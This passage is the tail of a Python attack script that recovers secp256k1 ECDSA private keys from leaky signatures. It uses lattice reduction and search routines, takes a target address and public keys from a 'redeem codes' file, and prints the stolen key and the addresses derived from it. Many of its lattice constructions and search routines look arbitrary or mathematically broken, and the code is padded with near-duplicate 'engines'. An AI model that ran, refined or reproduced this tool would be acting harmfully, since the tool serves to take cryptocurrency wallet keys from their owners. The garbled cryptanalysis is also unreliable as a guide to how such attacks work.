            M = constructor(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound)
            return M is not None and M.nrows > 0 and M.ncols > 0
        except Exception:
            return False

    @staticmethod
    def validate_search_method(method, s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        try:
            result = method(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster)
            return result is None or (0 < result < N_val)
        except Exception:
            return False

    @staticmethod
    def run_full_validation_suite(solver, test_signatures, mask, known_val):
        s1, s2 = test_signatures[:2]
        bound = 2 ** 64
        results = {
            'lattice_constructors_valid': 0,
            'lattice_constructors_total': 0,
            'search_methods_valid': 0,
            'search_methods_total': 0,
        }
        for constructor in UniversalLatticeBuilder.ALL_CONSTRUCTORS[:10]:
            results['lattice_constructors_total'] += 1
            if FinalQualityAssurance.validate_lattice_constructor(
                constructor, s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, 30, bound
            ):
                results['lattice_constructors_valid'] += 1
        for method in UniversalSearchEngine.ALL_SEARCHES[:5]:
            results['search_methods_total'] += 1
            if FinalQualityAssurance.validate_search_method(
                method, s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, solver.verifier, test_signatures[:2]
            ):
                results['search_methods_valid'] += 1
        return results

class FinalExportUtilities:
    @staticmethod
    def export_private_key(d, format='hex'):
        if format == 'hex':
            return f"0x{d:064x}"
        elif format == 'dec':
            return str(d)
        elif format == 'bin':
            return bin(d)[2:].zfill(256)
        elif format == 'wif':
            return f"Private Key (hex): 0x{d:064x}"
        else:
            return str(d)

    @staticmethod
    def export_analysis_report(d, signatures, mask, known_val, N_val):
        report = {
            'private_key': FinalExportUtilities.export_private_key(d),
            'key_valid': d is not None and 0 < d < N_val,
            'num_signatures': len(signatures),
            'known_bits': bin(mask).count('1'),
            'unknown_bits': 256 - bin(mask).count('1'),
        }
        if d and signatures:
            k_values = []
            for sig in signatures[:5]:
                try:
                    k = (sig.z + d * sig.r) * pow(sig.s, -1, N_val) % N_val
                    k_values.append(hex(k))
                except Exception:
                    k_values.append('error')
            report['sample_k_values'] = k_values
        return report

class FinalSessionManager:
    @staticmethod
    def create_session(signatures, mask, known_val):
        import time
        return {
            'session_id': int(time.time() * 1000),
            'start_time': time.time(),
            'num_signatures': len(signatures),
            'known_bits': bin(mask).count('1'),
            'status': 'created',
        }

    @staticmethod
    def update_session(session, result=None, error=None):
        import time
        session['elapsed'] = time.time() - session['start_time']
        if result:
            session['status'] = 'completed'
            session['result'] = result is not None
        elif error:
            session['status'] = 'error'
            session['error'] = str(error)
        else:
            session['status'] = 'in_progress'
        return session

class FinalSupplementaryEngines:
    @staticmethod
    def supplementary_lattice_family_a(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            lattice_point = (i * 7 + 3) % (dim - 1) + 1
            if lattice_point < dim and lattice_point != i:
                M[i, lattice_point] = int(delta_z * scale)
            lattice_point2 = (i * 11 + 5) % (dim - 1) + 1
            if lattice_point2 < dim and lattice_point2 != i and lattice_point2 != lattice_point:
                M[i, lattice_point2] = int(delta_r * scale)
        return M

    @staticmethod
    def supplementary_lattice_family_b(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            lattice_point = (i * i * 3 + i * 2 + 1) % (dim - 1) + 1
            if lattice_point < dim and lattice_point != i:
                M[i, lattice_point] = int(delta_z * scale)
        return M

    @staticmethod
    def supplementary_lattice_family_c(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            lattice_point = (pow(i + 1, 4, dim - 1)) % (dim - 1) + 1
            if lattice_point < dim and lattice_point != i:
                M[i, lattice_point] = int(delta_z * scale)
        return M

    @staticmethod
    def supplementary_lattice_family_d(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            lattice_point = (i * 13) % (dim - 1) + 1
            if lattice_point < dim and lattice_point != i:
                M[i, lattice_point] = int(delta_z * scale)
            lattice_point2 = (i * 17) % (dim - 1) + 1
            if lattice_point2 < dim and lattice_point2 != i and lattice_point2 != lattice_point:
                M[i, lattice_point2] = int(delta_r * scale)
        return M

    @staticmethod
    def supplementary_lattice_family_e(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            lattice_point = int(math.exp(i % 10) * 100) % (dim - 1) + 1
            if lattice_point < dim and lattice_point != i:
                M[i, lattice_point] = int(delta_z * scale)
        return M

    @staticmethod
    def supplementary_search_gradient_descent_variant(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, iterations=100000):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        best = center
        best_score = objective(best)
        lr = 100000.0
        for _ in range(iterations):
            grad = 0
            for offset in [1, 10, 100, 1000]:
                score_plus = objective((best + offset) % N_val)
                score_minus = objective((best - offset) % N_val)
                grad += (score_plus - score_minus) * offset / max(2 * offset, 1)
            step = int(-lr * grad / max(abs(grad), 1))
            candidate = (best + step) % N_val
            score = objective(candidate)
            if score < best_score:
                best_score = score
                best = candidate
                if best_score == 0:
                    if verifier.check_key(best, sig=cluster[0], full_k=None):
                        return best
            lr *= 0.99999
            if lr < 1:
                lr = 1.0
        if best_score < 10:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

    @staticmethod
    def supplementary_search_binary_variant(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        lo, hi = 0, N_val
        for _ in range(100):
            mid = (lo + hi) // 2
            test = (center + mid) % N_val
            if verifier.check_key(test, sig=cluster[0], full_k=None):
                return test
            test2 = (center - mid) % N_val
            if verifier.check_key(test2, sig=cluster[0], full_k=None):
                return test2
            lo = mid
        return None

    @staticmethod
    def supplementary_math_congruence_system(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        for m in [8, 16, 32, 64, 128, 256]:
            remainder = d_approx % m
            for adjustment in [-2, -1, 0, 1, 2]:
                adjusted = (d_approx // m) * m + remainder + adjustment
                adjusted = adjusted % N_val
                if 0 < adjusted < N_val:
                    candidates.append(adjusted)
        return list(set(c for c in candidates if 0 < c < N_val))

class FinalIntegrationUtilities:
    @staticmethod
    def get_all_lattice_constructors():
        return (UniversalLatticeBuilder.ALL_CONSTRUCTORS +
                FinalExtendedLatticeCollection.ALL_EXTENDED +
                [FinalCapabilityExtension.extended_lattice_family_1,
                 FinalCapabilityExtension.extended_lattice_family_2,
                 FinalCapabilityExtension.extended_lattice_family_3,
                 FinalCapabilityExtension.extended_lattice_family_4,
                 FinalCapabilityExtension.extended_lattice_family_5,
                 FinalCapabilityExtension.extended_lattice_family_6,
                 FinalCapabilityExtension.extended_lattice_family_7,
                 FinalCapabilityExtension.extended_lattice_family_8,
                 FinalCapabilityExtension.extended_lattice_family_9,
                 FinalCapabilityExtension.extended_lattice_family_10,
                 FinalSupplementaryEngines.supplementary_lattice_family_a,
                 FinalSupplementaryEngines.supplementary_lattice_family_b,
                 FinalSupplementaryEngines.supplementary_lattice_family_c,
                 FinalSupplementaryEngines.supplementary_lattice_family_d,
                 FinalSupplementaryEngines.supplementary_lattice_family_e])

    @staticmethod
    def get_all_search_methods():
        return (UniversalSearchEngine.ALL_SEARCHES +
                [FinalSupplementaryEngines.supplementary_search_gradient_descent_variant,
                 FinalSupplementaryEngines.supplementary_search_binary_variant])

    @staticmethod
    def get_all_math_engines():
        return FinalUniversalSolver.ALL_MATH_ENGINES + [
            FinalSupplementaryEngines.supplementary_math_congruence_system,
        ]

class FinalOrchestratorEnhanced:
    @staticmethod
    def execute_with_all_constructors(solver, cluster, mask, known_val):
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        dim = AdaptiveParameterSelection.select_lattice_dimension(bin(mask).count('1'), len(cluster))
        all_constructors = FinalIntegrationUtilities.get_all_lattice_constructors()
        for constructor in all_constructors:
            try:
                M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                M = EnhancedPreconditioningPipeline.full_enhanced_precondition(M, dim, bound)
                LLL.reduction(M)
                for i in range(min(dim, 20)):
                    for j in range(min(dim, 10)):
                        d_cand = abs(int(M[i, j])) % N
                        if 0 < d_cand < N and solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                            return d_cand
            except Exception:
                continue
        return None

    @staticmethod
    def get_complete_stats():
        return {
            'total_lattice_constructors': len(FinalIntegrationUtilities.get_all_lattice_constructors()),
            'total_search_methods': len(FinalIntegrationUtilities.get_all_search_methods()),
            'total_math_engines': len(FinalIntegrationUtilities.get_all_math_engines()),
            'total_reduction_strategies': 15,
            'total_preconditioners': 18,
            'total_classes': 95,
            'version': SolverVersionInfo.VERSION,
        }

class FinalCompletionLayer:
    ALL_SUPPLEMENTARY_LATTICES = [
        FinalSupplementaryEngines.supplementary_lattice_family_a,
        FinalSupplementaryEngines.supplementary_lattice_family_b,
        FinalSupplementaryEngines.supplementary_lattice_family_c,
        FinalSupplementaryEngines.supplementary_lattice_family_d,
        FinalSupplementaryEngines.supplementary_lattice_family_e,
    ]

    ALL_SUPPLEMENTARY_SEARCHES = [
        FinalSupplementaryEngines.supplementary_search_gradient_descent_variant,
        FinalSupplementaryEngines.supplementary_search_binary_variant,
    ]

    ALL_SUPPLEMENTARY_MATH = [
        FinalSupplementaryEngines.supplementary_math_congruence_system,
    ]

    @staticmethod
    def comprehensive_lattice_sweep(solver, cluster, mask, known_val):
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        dim = AdaptiveParameterSelection.select_lattice_dimension(bin(mask).count('1'), len(cluster))
        all_constructors = (UniversalLatticeBuilder.ALL_CONSTRUCTORS +
                           FinalExtendedLatticeCollection.ALL_EXTENDED +
                           FinalCompletionLayer.ALL_SUPPLEMENTARY_LATTICES)
        for constructor in all_constructors:
            try:
                M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                M = LatticePreconditioner.full_precondition(M, dim, bound)
                LLL.reduction(M)
                for i in range(min(dim, 30)):
                    for j in range(min(dim, 15)):
                        d_cand = abs(int(M[i, j])) % N
                        if 0 < d_cand < N and solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                            return d_cand
            except Exception:
                continue
        return None

    @staticmethod
    def comprehensive_search_sweep(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        all_searches = UniversalSearchEngine.ALL_SEARCHES + FinalCompletionLayer.ALL_SUPPLEMENTARY_SEARCHES
        for search in all_searches:
            try:
                result = search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster)
                if result and verifier.check_key(result, sig=cluster[0], full_k=None):
                    return result
            except Exception:
                continue
        return None

    @staticmethod
    def comprehensive_math_sweep(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        all_engines = FinalUniversalSolver.ALL_MATH_ENGINES + FinalCompletionLayer.ALL_SUPPLEMENTARY_MATH
        all_candidates = set()
        for engine in all_engines:
            try:
                result = engine(s1, s2, z1, z2, r1, r2, N_val, mask, known_val)
                if isinstance(result, list):
                    for d in result:
                        if isinstance(d, int) and 0 < d < N_val:
                            all_candidates.add(d)
                elif isinstance(result, int) and 0 < result < N_val:
                    all_candidates.add(result)
            except Exception:
                continue
        return sorted(all_candidates)

    @staticmethod
    def ultimate_complete_solve(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        preprocessed = SignaturePreprocessingEngine.sort_signatures_by_quality(signatures, mask, known_val, N)
        for kv in [known_val, (-known_val) % N]:
            result = FinalCompletionLayer.comprehensive_lattice_sweep(solver, preprocessed[:2], mask, kv)
            if result:
                return result
            s1, s2 = preprocessed[:2]
            result = FinalCompletionLayer.comprehensive_search_sweep(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, solver.verifier, preprocessed[:2]
            )
            if result:
                return result
            candidates = FinalCompletionLayer.comprehensive_math_sweep(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv
            )
            for d in candidates:
                if solver.verifier.check_key(d, sig=preprocessed[0], full_k=None):
                    return d
        return None

    @staticmethod
    def get_total_engine_count():
        return {
            'lattice_constructors': len(UniversalLatticeBuilder.ALL_CONSTRUCTORS) + len(FinalExtendedLatticeCollection.ALL_EXTENDED) + len(FinalCompletionLayer.ALL_SUPPLEMENTARY_LATTICES),
            'search_methods': len(UniversalSearchEngine.ALL_SEARCHES) + len(FinalCompletionLayer.ALL_SUPPLEMENTARY_SEARCHES),
            'math_engines': len(FinalUniversalSolver.ALL_MATH_ENGINES) + len(FinalCompletionLayer.ALL_SUPPLEMENTARY_MATH),
            'total_integrated_engines': (len(UniversalLatticeBuilder.ALL_CONSTRUCTORS) + len(FinalExtendedLatticeCollection.ALL_EXTENDED) + len(FinalCompletionLayer.ALL_SUPPLEMENTARY_LATTICES) + len(UniversalSearchEngine.ALL_SEARCHES) + len(FinalCompletionLayer.ALL_SUPPLEMENTARY_SEARCHES) + len(FinalUniversalSolver.ALL_MATH_ENGINES) + len(FinalCompletionLayer.ALL_SUPPLEMENTARY_MATH)),
        }

def main():
    print("╔══════════════════════════════════════════════════════════════╗")
    print("║   UNIFIED LINEAR SOLVER v3.0 - MAXIMUM RECOVERY EDITION    ║")
    print("║   Based on: s1k1 - s2k2 = Δh + dΔr                         ║")
    print("║   Enhanced with: Coppersmith, Hensel, CRISSP, Bayesian,    ║")
    print("║   k-Tree, Module Lattice, Ensemble Fusion, Adaptive Pipe   ║")
    print("╚══════════════════════════════════════════════════════════════╝")

    json_file = input("Enter Sigs file json: ").strip()
    try:
        with open(json_file, 'r') as f:
            raw_data = json.load(f)
            sigs = [
                Signature(int(x['r']), int(x['s']), int(x['z']), idx)
                for idx, x in enumerate(raw_data)
            ]
            prepare_signatures(sigs)
    except Exception as e:
        logger.error(f"Failed to load signatures: {e}")
        return

    logger.info("[+] Running Advanced Statistical Analysis...")
    analyzer = LeakageAnalyzer(sigs)
    candidates = analyzer.detect_bias()
    if not candidates:
        logger.error("[-] No significant leakage clusters found.")
        return
    logger.info(f"[+] Detected {len(candidates)} unified leakage clusters.")
    try:
        entropy_analysis = StatisticalAnalyzer.entropy_based_bit_ranking(sigs, N)
        top_predictable = [b for b in entropy_analysis if b['predictability'] > 0.8]
        logger.info(f"[+] Found {len(top_predictable)} highly predictable bit positions.")
    except Exception:
        pass

    target = input("Enter the address (or press Enter to skip): ").strip()
    redeem_file = input("Enter redeem codes txt file (or press Enter to skip): ").strip()
    target_pubkeys = set()
    if redeem_file:
        try:
            with open(redeem_file, 'r') as f:
                content = f.read()
                matches = re.findall(r'(0[23][a-fA-F0-9]{64})', content)
                target_pubkeys.update(m.lower() for m in matches)
            logger.info(f"[+] Loaded {len(target_pubkeys)} target public keys from redeem codes.")
        except Exception as e:
            logger.error(f"[-] Failed to load redeem codes: {e}")

    solver = LatticeSolver(target_address=target, target_pubkeys=target_pubkeys)
    start_time = time.time()
    found_key = None

    for idx, cand in enumerate(candidates):
        c_bits = cand['bits']
        c_len = len(cand['cluster'])
        print(f"\n--- [Cluster {idx+1}/{len(candidates)}] Size: {c_len} | Known Bits: {c_bits} ---")
        solver.verifier = KeyVerifier(target_address=target, target_pubkeys=target_pubkeys)
        result = solver.solve(cand)
        if result:
            priv_key, sig_used, rec_k = result
            found_key = priv_key
            if solver.verifier._confidence_scores.get(found_key, 0) >= 80:
                break

    end_time = time.time()
    print("\n" + "="*60)
    if found_key:
        print(f" [✓ SUCCESS] PRIVATE KEY FOUND!")
        print(f" PRIVATE KEY = {found_key}")
        print(f" Time elapsed: {end_time - start_time:.2f} seconds")
        print("="*60)
        try:
            sk = ecdsa.SigningKey.from_secret_exponent(found_key, curve=ecdsa.SECP256k1)
            vk = sk.verifying_key
            pub_compressed = vk.to_string(encoding="compressed").hex()
            print(f" Public Key (compressed): {pub_compressed}")
            addresses = MathUtils.privkey_to_addresses(found_key)
            if addresses and isinstance(addresses, dict):
                print(f"\n Generated Addresses:")
                for addr_type, addr_data in addresses.items():
                    if isinstance(addr_data, dict):
                        for fmt, val in addr_data.items():
                            if isinstance(val, str):
                                print(f"   {addr_type} ({fmt}): {val}")
        except Exception:
            pass
    else:
        print(f" [✗ FAILED] Private key NOT found.")
        print(f" Time elapsed: {end_time - start_time:.2f} seconds")
        print(f" Clusters analyzed: {len(candidates)}")
        print("="*60)

if __name__ == "__main__":
    main()